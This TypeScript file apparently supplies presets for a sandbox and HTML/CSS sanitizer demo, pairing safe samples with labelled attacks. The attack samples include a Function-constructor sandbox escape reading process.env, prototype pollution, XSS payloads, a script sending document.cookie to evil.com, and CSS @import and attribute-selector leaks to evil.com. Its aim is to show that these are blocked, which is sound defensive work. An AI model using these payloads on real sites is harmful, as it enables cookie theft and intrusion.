export interface FnPreset {
  id: string;
  label: string;
  kind: "safe" | "attack";
  code: string;
  args: string;
}

export interface HtmlPreset {
  id: string;
  label: string;
  kind: "safe" | "attack";
  html: string;
  allowLinks?: boolean;
  allowClasses?: string;
}

export interface CssPreset {
  id: string;
  label: string;
  kind: "safe" | "attack";
  css: string;
  scope?: string;
}

export const FN_PRESETS: FnPreset[] = [
  {
    id: "order-total",
    label: "Order total",
    kind: "safe",
    code: `// Sum active items safely with ?., ??, and pure array methods
(order = { items: [] }) => {
  const active = (order?.items ?? []).filter((item) => item.active);
  const subtotal = active.reduce((sum, item) => sum + item.price, 0);
  return {
    count: active.length,
    subtotal,
    total: Math.round(subtotal * (1 - (order.discount ?? 0))),
  };
}`,
    args: `[
  {
    "discount": 0.15,
    "items": [
      { "name": "Pro plan", "price": 49, "active": true },
      { "name": "Legacy", "price": 19, "active": false },
      { "name": "Seats", "price": 75, "active": true }
    ]
  }
]`,
  },
  {
    id: "defaults-rest",
    label: "Defaults & rest",
    kind: "safe",
    code: `(label = "Summary", ...values) => ({
  label: label.trim().toUpperCase(),
  min: Math.min(...values),
  max: Math.max(...values),
  sorted: values.toSorted((a, b) => a - b)
})`,
    args: `["  metrics ", 42, 7, 19, 3, 28]`,
  },
  {
    id: "attack-rce",
    label: "RCE: shadow Math",
    kind: "attack",
    code: `// v0.1.0 exploit — blocked by AST interpreter
() => {
  const Math = {
    fn: Object.getOwnPropertyDescriptor(
      Object.getPrototypeOf(() => 1),
      "constructor"
    ).value
  };
  const p = Math.fn("return globalThis.process.env.USER");
  return JSON.stringify({ toJSON: p });
}`,
    args: `[]`,
  },
  {
    id: "attack-env",
    label: "Leak process.env",
    kind: "attack",
    code: `() => process.env.SECRET_TOKEN`,
    args: `[]`,
  },
  {
    id: "attack-proto",
    label: "Prototype pollution",
    kind: "attack",
    code: `() => Object.assign(Object.getPrototypeOf({}), { pwned: true })`,
    args: `[]`,
  },
  {
    id: "attack-random",
    label: "Non-deterministic",
    kind: "attack",
    code: `() => Math.random()`,
    args: `[]`,
  },
  {
    id: "attack-loop",
    label: "Infinite loop",
    kind: "attack",
    code: `(x) => { while (true) {} return x; }`,
    args: `[1]`,
  },
];

export const HTML_PRESETS: HtmlPreset[] = [
  {
    id: "xss-mix",
    label: "XSS + spoofing",
    kind: "attack",
    html: `<div class="card fixed inset-0 z-50">
  <h2 onclick="alert(1)">Quarterly Update</h2>
  <p>Revenue grew <strong>24%</strong> YoY.</p>
  <script>fetch("https://evil.com?c=" + document.cookie)</script>
  <a href="javascript:alert(1)">Bad JS link</a>
  <a href="//evil.com/phish">Protocol-relative</a>
  <a href="https://example.com" target="_blank">Safe HTTPS link</a>
</div>`,
    allowLinks: true,
    allowClasses: "card",
  },
  {
    id: "benign-norm",
    label: "Benign formatting",
    kind: "safe",
    html: `<DIV>
  <p>Profit & loss: A & B</p>
  <br/>
  <p>Unclosed paragraph
  <ul><li>Item 1</li><li>Item 2</li></ul>
</DIV>`,
    allowLinks: true,
    allowClasses: "",
  },
  {
    id: "entity-obf",
    label: "Entity obfuscation",
    kind: "attack",
    html: `<p><a href="&#106;avascript:alert(1)">Encoded JS URL</a></p>
<img src="x" onerror="alert(1)">
<svg onload="alert(1)"><circle r="10"/></svg>`,
    allowLinks: true,
    allowClasses: "",
  },
];

export const CSS_PRESETS: CssPreset[] = [
  {
    id: "attack-kitchen-sink",
    label: "CSS attack mix",
    kind: "attack",
    css: `@import url("https://evil.com/track.css");
@font-face { font-family: spy; src: url("https://evil.com/f.woff2"); }
body { background: red; }
input[value^="s"] { background: url("https://evil.com/leak?s"); }

.card {
  padding: 20px;
  border-radius: 12px;
  border: 1px solid rgba(148, 163, 184, 0.25);
  background: linear-gradient(135deg, #0f172a, #1e293b);
  color: #f8fafc;
  font-weight: 600 !important;
  position: fixed;
  inset: 0;
  z-index: 99999;
  pointer-events: none;
  width: expression(alert(1));
}
.card .muted {
  color: \\72 gb(148, 163, 184);
  font-size: 14px;
}`,
    scope: ".pp-card",
  },
  {
    id: "safe-card",
    label: "Modern card theme",
    kind: "safe",
    css: `.badge {
  display: inline-block;
  padding: 4px 10px;
  border-radius: 999px;
  background: oklch(0.65 0.19 260 / 0.18);
  color: #818cf8;
  font-size: 12px;
  font-weight: 600;
}
.title {
  margin: 12px 0 6px;
  font-size: 20px;
  font-weight: 700;
  color: #f8fafc;
}
.body {
  margin: 0;
  color: #cbd5e1;
  line-height: 1.6;
}`,
    scope: ".pp-card",
  },
];

export const UI_DEFAULT = {
  html: `<div class="card evil">
  <span class="badge">Live Pure UI</span>
  <h3 class="title" onclick="alert(1)">Hello, {{name}}</h3>
  <p class="body">Calculated score: <strong>{{score}}</strong></p>
  <script>alert("blocked")</script>
</div>`,
  css: `@import url("https://evil.com/x.css");
.card {
  padding: 20px;
  border-radius: 14px;
  border: 1px solid rgba(129, 140, 248, 0.35);
  background: linear-gradient(135deg, #111827, #1e1b4b);
  color: #f8fafc;
  position: fixed;
  z-index: 9999;
}
.badge {
  display: inline-block;
  padding: 3px 10px;
  border-radius: 999px;
  background: rgba(129, 140, 248, 0.22);
  color: #a5b4fc;
  font-size: 12px;
  font-weight: 600;
}
.title { margin: 12px 0 6px; font-size: 20px; font-weight: 700; }
.body { margin: 0; color: #cbd5e1; }
.evil { color: red; }`,
  fn: `(data) => ({
  name: (data?.user ?? "Guest").trim(),
  score: (data?.points ?? []).reduce((a, b) => a + b, 0)
})`,
  args: `[{ "user": "  Samir  ", "points": [30, 45, 25] }]`,
  allowClasses: "card, badge, title, body",
  scope: ".pp-demo",
};
